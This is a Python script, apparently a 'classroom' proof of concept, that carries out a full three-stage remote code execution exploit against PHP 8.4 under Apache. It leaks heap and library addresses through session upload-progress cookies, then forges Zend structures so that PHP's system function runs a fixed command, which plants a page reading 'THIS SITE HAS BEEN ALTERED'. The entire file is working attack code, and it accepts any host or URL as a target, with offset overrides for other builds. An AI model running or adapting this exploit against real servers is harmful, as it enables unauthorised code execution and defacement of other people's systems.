#!/usr/bin/env python3
"""SAHMSEC's PHP2Shell classroom PoC.

The target is a single --target value: a host, IP, host:port, or full URL. Run it
against the local lab or a system you are authorized to test.
"""

from __future__ import annotations

import argparse
import ipaddress
import re
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from collections import Counter

LAB_PORT = 8088
TARGET_PATH = "/index.php"
PROOF_PATH = "/uploads/p.php"
PROOF_COMMAND = "cp /a /u/p.php"

# Offsets for the pinned php:8.4.26-apache image. Override them for other builds.
DEFAULT_ZIF_OFFSET = 0x465370
DEFAULT_DTOR_OFFSET = 0x65EB60
HEAP_STRING_OFFSET = 0x690D8
HEAP_LIMIT_MB = 12
UPLOAD_BOUNDARY = b"S" * 17
TRIGGER_BOUNDARY = b"B" * 10
ROTATE_BOUNDARY = b"BNDRY12345"
SESSION_ID = b"attacksessionid0001"

# The heap leak only lines up for some process layouts. Restarting the local lab
# gives Apache a new layout, so the PoC can retry on its own.
LAB_CONTAINER = "php2shell-poc-target"
DEFAULT_RELAYOUT_TRIES = 15


HOSTNAME_RE = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?"
    r"(?:\.[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*$"
)


def validate_host(target: str) -> str:
    try:
        return str(ipaddress.ip_address(target))
    except ValueError:
        if not HOSTNAME_RE.match(target):
            raise ValueError(
                f"target must be an IP address or a valid domain name, got {target!r}"
            )
        return target


def url_host(host: str) -> str:
    """Bracket IPv6 literals for URLs and the Host header."""
    return f"[{host}]" if ":" in host else host


def parse_target(target: str, port_override: int | None = None) -> tuple[str, int, str]:
    """Accept a bare host, IP, host:port, or URL and return (host, port, scheme)."""
    raw = target.strip()
    if not raw:
        raise ValueError("target must not be empty")
    explicit_scheme = "://" in raw
    if not explicit_scheme:
        raw = "http://" + raw
    parsed = urllib.parse.urlsplit(raw)
    scheme = parsed.scheme.lower()
    if scheme not in ("http", "https"):
        raise ValueError(f"target scheme must be http or https, got {scheme!r}")
    if not parsed.hostname:
        raise ValueError(f"target has no host, got {target!r}")
    if parsed.username or parsed.password:
        raise ValueError("target must not include a username or password")
    if parsed.path not in ("", "/") or parsed.query or parsed.fragment:
        raise ValueError("target must be an origin without a path, query, or fragment")
    host = validate_host(parsed.hostname)

    if port_override is not None:
        port = port_override
    elif parsed.port is not None:
        port = parsed.port
    elif explicit_scheme:
        port = 443 if scheme == "https" else 80
    else:
        port = LAB_PORT
    if not 1 <= port <= 65535:
        raise ValueError(f"target port must be 1-65535, got {port}")
    return host, port, scheme


def encode_form(parts: list[dict], boundary: bytes) -> bytes:
    """Encode the exact multipart fields used by the lab's three requests."""
    body = bytearray()
    for item in parts:
        name = item["name"].encode("ascii")
        body.extend(b"--" + boundary + b"\r\n")
        body.extend(b'Content-Disposition: form-data; name="' + name + b'"')
        if "filename" in item:
            filename = item["filename"].encode("ascii")
            body.extend(b'; filename="' + filename + b'"')
            body.extend(b"\r\nContent-Type: application/octet-stream")
        body.extend(b"\r\n\r\n" + item["data"] + b"\r\n")
    body.extend(b"--" + boundary + b"--\r\n")
    return bytes(body)


class LocalPhp:
    """Small HTTP/1.1 client that streams the intentionally large upload."""

    def __init__(
        self,
        target: str,
        port: int | None = None,
        timeout: float = 30.0,
    ) -> None:
        self.host, self.port, self.scheme = parse_target(target, port)
        self.path = TARGET_PATH
        self.timeout = timeout

    def post(
        self,
        parts: list[dict],
        boundary: bytes,
        *,
        read_cap: int = 1 << 20,
        timeout: float | None = None,
        extra_headers: dict[str, str] | None = None,
    ) -> bytes:
        payload = encode_form(parts, boundary)
        headers = [
            f"POST {self.path} HTTP/1.1",
            f"Host: {url_host(self.host)}:{self.port}",
            f"Content-Type: multipart/form-data; boundary={boundary.decode('ascii')}",
            f"Content-Length: {len(payload)}",
            "Connection: close",
        ]
        for key, value in (extra_headers or {}).items():
            headers.insert(-1, f"{key}: {value}")
        request_headers = ("\r\n".join(headers) + "\r\n\r\n").encode("ascii")

        sock = socket.create_connection((self.host, self.port), timeout=self.timeout)
        if self.scheme == "https":
            context = ssl.create_default_context()
            sock = context.wrap_socket(sock, server_hostname=self.host)
        sock.settimeout(timeout or self.timeout)
        try:
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except OSError:
            pass

        response = bytearray()

        def collect_reply() -> None:
            try:
                while len(response) < read_cap:
                    block = sock.recv(65536)
                    if not block:
                        break
                    response.extend(block)
            except OSError:
                # The deliberately exhausted worker can reset its connection.
                return

        reader = threading.Thread(target=collect_reply, daemon=True)
        reader.start()
        try:
            try:
                sock.sendall(request_headers)
                view = memoryview(payload)
                for start in range(0, len(payload), 262144):
                    sock.sendall(view[start : start + 262144])
            except OSError:
                # Some requests intentionally make PHP abort while uploading.
                pass
            reader.join(timeout=(timeout or self.timeout) + 1)
            return bytes(response)
        finally:
            sock.close()

    def rotate_worker(self) -> None:
        """Make Apache prefork replace the worker after the OOM request."""
        print("[*] rotating the lab PHP worker", flush=True)
        fields = [
            {"name": f"f{i:04d}"[:5], "data": b"V" * 3000}
            for i in range(1001)
        ]
        fields.extend(
            [
                {"name": "PHPSESSID", "data": b"\x00"},
                {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"},
                file_field(),
                oversized_field(),
            ]
        )
        self.post(fields, UPLOAD_BOUNDARY, timeout=max(90, self.timeout))
        time.sleep(0.3)

        # A fresh session request walks the cleanup path in the new worker.
        follow_up = [
            {"name": "PHPSESSID", "data": SESSION_ID},
            {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"},
        ]
        self.post(follow_up, ROTATE_BOUNDARY, read_cap=65536, timeout=20)
        time.sleep(0.5)

    def leak_heap_base(self) -> int:
        """Stage 1: recover the Zend allocator chunk from the session cookie."""
        fields = [
            {"name": f"p{i:04d}", "data": b"x"}
            for i in range(1001)
        ]
        fields.extend(
            [
                {"name": "PHPSESSID", "data": b"\x00"},
                {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"},
                file_field(),
                oversized_field(),
            ]
        )
        self.post(fields, UPLOAD_BOUNDARY, timeout=max(90, self.timeout))
        time.sleep(0.2)

        fields = [
            {"name": "PHPSESSID", "data": SESSION_ID},
            {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"},
        ]
        for index in range(841):
            value = (f"v{index:04d}" + "x" * 44)[:48]
            fields.append({"name": str(1000 + index), "data": value.encode()})

        forged_string = bytearray(b"A" * 79)
        struct.pack_into("<Q", forged_string, 0x10, 0x1000)
        forged_string[0x18] = ord("L")
        fields.append({"name": "1999", "data": bytes(forged_string)})

        reply = self.post(fields, TRIGGER_BOUNDARY, read_cap=9 << 20)
        header = reply.partition(b"\r\n\r\n")[0]
        status = header.splitlines()[0].decode("ascii", "replace") if header else "<no response>"
        cookie = cookie_from_reply(reply)
        print(f"[*] stage 1 response: {status}; PHPSESSID bytes={len(cookie)}", flush=True)
        return heap_base_from_cookie(cookie)

    def leak_php_base(self, dtor_offset: int) -> int:
        """Stage 2: recover libphp.so's base using the destructor pointer."""
        fields = [
            {"name": f"f{i:04d}"[:5], "data": b"x" * 39}
            for i in range(1001)
        ]
        fields.extend(
            [
                {"name": "PHPSESSID", "data": b"\x00"},
                {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"},
                file_field(),
                oversized_field(),
            ]
        )
        self.post(fields, UPLOAD_BOUNDARY, timeout=max(90, self.timeout))
        time.sleep(0.2)

        fields = [
            {"name": "PHPSESSID", "data": SESSION_ID},
            {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"},
        ]
        for outer in range(983):
            copies = 16 if outer == 406 else 1
            for inner in range(copies):
                fields.append(
                    {
                        "name": f"a{outer:04d}[{inner}]",
                        "data": b"x" * 16,
                    }
                )

        reply = self.post(fields, TRIGGER_BOUNDARY)
        header = reply.partition(b"\r\n\r\n")[0]
        status = header.splitlines()[0].decode("ascii", "replace") if header else "<no response>"
        cookie = cookie_from_reply(reply)
        print(f"[*] stage 2 response: {status}; PHPSESSID bytes={len(cookie)}", flush=True)
        return php_base_from_cookie(cookie, dtor_offset)

    def fire_fixed_command(self, heap_data: int, system_function: int) -> None:
        """Stage 3: shape cleanup data to call PHP's system with the fixed command."""
        fields = [
            {"name": "PHPSESSID", "data": b"a" * 19},
            {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"p" * 3},
        ]
        for number in range(6):
            fields.append(
                {
                    "name": f"p{number:030d}",
                    "data": b"V" * 31,
                }
            )
        fields.extend([file_field(), oversized_field()])
        self.post(
            fields,
            UPLOAD_BOUNDARY,
            timeout=max(90, self.timeout),
            extra_headers={"Cookie": "PHPSESSID=" + "a" * 32},
        )
        time.sleep(0.3)

        fake_table = forged_table(heap_data, system_function)
        carrier = struct.pack("<II", 1, 0x1A) + struct.pack("<Q", heap_data)[:7]
        fields = [
            {"name": "PHPSESSID", "data": SESSION_ID},
            {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"},
            {"name": "f00", "data": b"F" * 15},
            {"name": "f01", "data": b"F" * 15},
            {"name": "g00", "data": carrier},
        ]
        for number in range(15):
            fields.append(
                {
                    "name": f"a{number:030d}"[:31],
                    "data": fake_table,
                }
            )
        self.post(fields, TRIGGER_BOUNDARY, read_cap=65536, timeout=30)


def file_field() -> dict:
    return {"name": "f", "filename": "a.txt", "data": b"A" * 64}


def oversized_field() -> dict:
    return {"name": "big", "data": b"B" * (HEAP_LIMIT_MB * 1024 * 1024)}


def cookie_from_reply(reply: bytes) -> bytes:
    match = re.search(rb"(?im)^Set-Cookie:\s*PHPSESSID=([^;\r\n]+)", reply)
    if not match:
        return b""
    return urllib.parse.unquote_to_bytes(match.group(1).decode("latin1"))


def heap_base_from_cookie(cookie: bytes) -> int:
    if len(cookie) < 1000:
        print("[-] heap cookie missing or shorter than 1000 bytes", flush=True)
        return 0
    candidates: Counter[int] = Counter()
    for position in range(len(cookie) - 7):
        pointer = int.from_bytes(cookie[position : position + 8], "little")
        if 0x700000000000 <= pointer < 0x800000000000:
            candidates[pointer & ~0x1FFFFF] += 1
    if not candidates:
        print("[-] heap cookie contains no pointer-like values in the expected range", flush=True)
        return 0
    base, repeats = candidates.most_common(1)[0]
    if repeats < 8:
        print(f"[-] strongest heap-base candidate repeated {repeats} times; need 8", flush=True)
    return base if repeats >= 8 else 0


def php_base_from_cookie(cookie: bytes, destructor_offset: int) -> int:
    if len(cookie) < 16:
        print("[-] library cookie missing or shorter than 16 bytes", flush=True)
        return 0
    destructor_pointer = int.from_bytes(cookie[8:16], "little")
    if not 0x700000000000 <= destructor_pointer < 0x800000000000:
        print("[-] library cookie has no pointer in the expected range", flush=True)
        return 0
    if (destructor_pointer & 0xFFF) != (destructor_offset & 0xFFF):
        print(
            f"[-] destructor offset low bits mismatch: cookie=0x{destructor_pointer & 0xFFF:x}, "
            f"configured=0x{destructor_offset & 0xFFF:x}",
            flush=True,
        )
        return 0
    base = destructor_pointer - destructor_offset
    if base & 0xFFF:
        print("[-] derived library base is not page-aligned", flush=True)
        return 0
    return base


def forged_table(heap_data: int, system_function: int) -> bytes:
    """Build the lab-specific fake Zend structures used by the final request."""
    command = PROOF_COMMAND.encode("ascii")
    table = bytearray(167)

    # A fake HashTable and execution frame point at zif_system.
    struct.pack_into("<II", table, 0x00, 1, 7)
    struct.pack_into("<II", table, 0x08, 0x10, 0xFFFFFFF8)
    struct.pack_into("<Q", table, 0x10, heap_data + 0x20)
    struct.pack_into("<II", table, 0x18, 1, 1)
    struct.pack_into("<II", table, 0x20, 8, 0)
    struct.pack_into("<Q", table, 0x28, 0)
    struct.pack_into("<Q", table, 0x30, system_function)

    frame = 0x20
    struct.pack_into("<Q", table, frame + 0x00, 0)
    struct.pack_into("<Q", table, frame + 0x08, 0)
    struct.pack_into("<Q", table, frame + 0x10, system_function)
    struct.pack_into("<Q", table, frame + 0x18, 0)
    struct.pack_into("<Q", table, frame + 0x20, 0)
    struct.pack_into("<I", table, frame + 0x28, 0)
    struct.pack_into("<I", table, frame + 0x2C, 1)
    struct.pack_into("<Q", table, frame + 0x30, 0)
    struct.pack_into("<Q", table, frame + 0x38, 0)
    struct.pack_into("<I", table, frame + 0x40, 0)
    struct.pack_into("<Q", table, frame + 0x50, heap_data + 0x80)
    struct.pack_into("<I", table, frame + 0x58, 6)

    # Inline zend_string containing only the hardcoded proof command.
    struct.pack_into("<II", table, 0x80, 1, 0x106)
    struct.pack_into("<Q", table, 0x88, 0)
    struct.pack_into("<Q", table, 0x90, len(command))
    table[0x98 : 0x98 + len(command)] = command
    table[0x98 + len(command)] = 0
    return bytes(table)


def proof_is_visible(target: str, port: int = LAB_PORT, scheme: str = "http") -> bool:
    try:
        proof_url = f"{scheme}://{url_host(target)}:{port}{PROOF_PATH}"
        with urllib.request.urlopen(proof_url, timeout=5) as response:
            return response.status == 200 and b"THIS SITE HAS BEEN ALTERED" in response.read(1 << 20)
    except (OSError, urllib.error.URLError):
        return False


def is_loopback_host(host: str) -> bool:
    try:
        return ipaddress.ip_address(host).is_loopback
    except ValueError:
        return host.lower() == "localhost"


def docker_command() -> str | None:
    return shutil.which("docker") or shutil.which("docker.exe")


def docker_available() -> bool:
    return docker_command() is not None


def run_docker(arguments: list[str], timeout: float = 120.0) -> subprocess.CompletedProcess[str] | None:
    docker = docker_command()
    if docker is None:
        return None
    try:
        return subprocess.run(
            [docker, *arguments],
            capture_output=True,
            text=True,
            timeout=timeout,
        )
    except (OSError, subprocess.SubprocessError):
        return None


def local_lab_running() -> bool:
    result = run_docker(["inspect", "--format", "{{.State.Running}}", LAB_CONTAINER], timeout=15)
    return result is not None and result.returncode == 0 and result.stdout.strip() == "true"


def clear_local_proof() -> None:
    run_docker(["exec", LAB_CONTAINER, "rm", "-f", "/u/p.php"], timeout=15)


def site_ready(host: str, port: int, scheme: str, timeout: float = 2.0) -> bool:
    target_url = f"{scheme}://{url_host(host)}:{port}{TARGET_PATH}"
    try:
        with urllib.request.urlopen(target_url, timeout=timeout) as response:
            return response.status == 200
    except (OSError, urllib.error.URLError):
        return False


def restart_local_lab(host: str, port: int, scheme: str) -> bool:
    result = run_docker(["restart", LAB_CONTAINER])
    if result is None or result.returncode != 0:
        return False
    for _ in range(60):
        if site_ready(host, port, scheme):
            return True
        time.sleep(0.5)
    return False


def find_heap_base(client: LocalPhp, attempts: int) -> int:
    for attempt in range(1, attempts + 1):
        print(
            f"[*] stage 1: looking for the PHP heap address (attempt {attempt}/{attempts})",
            flush=True,
        )
        heap = client.leak_heap_base()
        if heap:
            return heap
        print(f"[-] heap leak missed (attempt {attempt}/{attempts})", flush=True)
        if attempt < attempts:
            client.rotate_worker()
    return 0


def find_library_base(client: LocalPhp, destructor_offset: int, attempts: int) -> int:
    for attempt in range(1, attempts + 1):
        print(
            f"[*] stage 2: looking for the PHP library address (attempt {attempt}/{attempts})",
            flush=True,
        )
        library = client.leak_php_base(destructor_offset)
        if library:
            return library
        print(f"[-] library leak missed (attempt {attempt}/{attempts})", flush=True)
        if attempt < attempts:
            client.rotate_worker()
    return 0


def run_exploit(
    client: LocalPhp,
    args: argparse.Namespace,
    *,
    layout_retry: bool,
    proof_url: str,
) -> bool:
    client.rotate_worker()
    heap = find_heap_base(client, 1 if layout_retry else 3)
    if not heap:
        print("[-] heap address was not found in this layout", flush=True)
        return False
    print(f"[+] heap address: 0x{heap:x}", flush=True)

    client.rotate_worker()
    library = find_library_base(client, args.dtor_offset, 2 if layout_retry else 3)
    if not library:
        print("[-] PHP library address was not found", flush=True)
        return False
    print(f"[+] PHP library address: 0x{library:x}", flush=True)

    client.rotate_worker()
    heap_data = heap + HEAP_STRING_OFFSET
    system_function = library + args.zif_offset
    print("[*] stage 3: sending the fixed proof request", flush=True)
    for attempt in range(1, 4):
        client.fire_fixed_command(heap_data, system_function)
        time.sleep(0.8)
        if proof_is_visible(client.host, client.port, client.scheme):
            print(f"[+] proof: created {proof_url}", flush=True)
            return True
        print(f"[-] waiting for proof (try {attempt}/3)", flush=True)
        client.rotate_worker()
    return False


def main() -> int:
    parser = argparse.ArgumentParser(
        description="SAHMSEC PHP2Shell PoC for the classroom lab"
    )
    parser.add_argument(
        "--target",
        required=True,
        help=(
            "Target host, IP, host:port, or URL, e.g. 127.0.0.1, "
            "example.com:8088, https://example.com. A bare host uses http "
            f"and port {LAB_PORT}; a URL uses its own scheme and port."
        ),
    )
    parser.add_argument(
        "--zif-offset",
        type=lambda value: int(value, 0),
        default=DEFAULT_ZIF_OFFSET,
        help=(
            "zif_system offset. Defaults to the pinned image value "
            f"0x{DEFAULT_ZIF_OFFSET:x}."
        ),
    )
    parser.add_argument(
        "--dtor-offset",
        type=lambda value: int(value, 0),
        default=DEFAULT_DTOR_OFFSET,
        help=(
            "zval_ptr_dtor offset. Defaults to the pinned image value "
            f"0x{DEFAULT_DTOR_OFFSET:x}."
        ),
    )
    parser.add_argument(
        "--no-auto-restart",
        action="store_true",
        help=(
            "Do not restart the local lab container when the heap layout "
            "does not cooperate."
        ),
    )
    parser.add_argument(
        "--relayout-tries",
        type=int,
        default=DEFAULT_RELAYOUT_TRIES,
        help=(
            "Number of local heap-layout restarts to try "
            f"(default: {DEFAULT_RELAYOUT_TRIES})."
        ),
    )
    args = parser.parse_args()

    if args.zif_offset <= 0 or args.dtor_offset <= 0:
        parser.error("function offsets must be positive")
    if args.relayout_tries < 1:
        parser.error("relayout tries must be positive")
    try:
        client = LocalPhp(args.target)
    except ValueError as error:
        parser.error(str(error))
    target_url = f"{client.scheme}://{url_host(client.host)}:{client.port}{TARGET_PATH}"
    proof_url = f"{client.scheme}://{url_host(client.host)}:{client.port}{PROOF_PATH}"
    print(f"SAHMSEC target: {target_url}", flush=True)
    print(f"Fixed command: {PROOF_COMMAND}", flush=True)

    can_relayout = (
        not args.no_auto_restart
        and is_loopback_host(client.host)
        and docker_available()
        and local_lab_running()
    )
    if is_loopback_host(client.host) and not can_relayout and not args.no_auto_restart:
        print(
            "[!] local lab container not detected; heap-layout restarts are disabled",
            file=sys.stderr,
        )

    tries = args.relayout_tries if can_relayout else 1
    for layout_attempt in range(1, tries + 1):
        if layout_attempt > 1:
            print(
                f"[*] heap layout did not line up; restarting the local lab "
                f"({layout_attempt}/{tries})",
                flush=True,
            )
            if not restart_local_lab(client.host, client.port, client.scheme):
                print("[-] could not restart the local lab container", file=sys.stderr)
                return 1
        if can_relayout:
            clear_local_proof()
        try:
            if run_exploit(
                client,
                args,
                layout_retry=can_relayout,
                proof_url=proof_url,
            ):
                return 0
        except OSError as error:
            print(f"[-] could not reach {target_url}: {error}", file=sys.stderr)
            print("    start the lab with: docker compose up -d", file=sys.stderr)
            return 1
        if not can_relayout:
            break

    print("No proof page appeared; no success is claimed.", file=sys.stderr)
    return 1


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except KeyboardInterrupt:
        raise SystemExit(130)
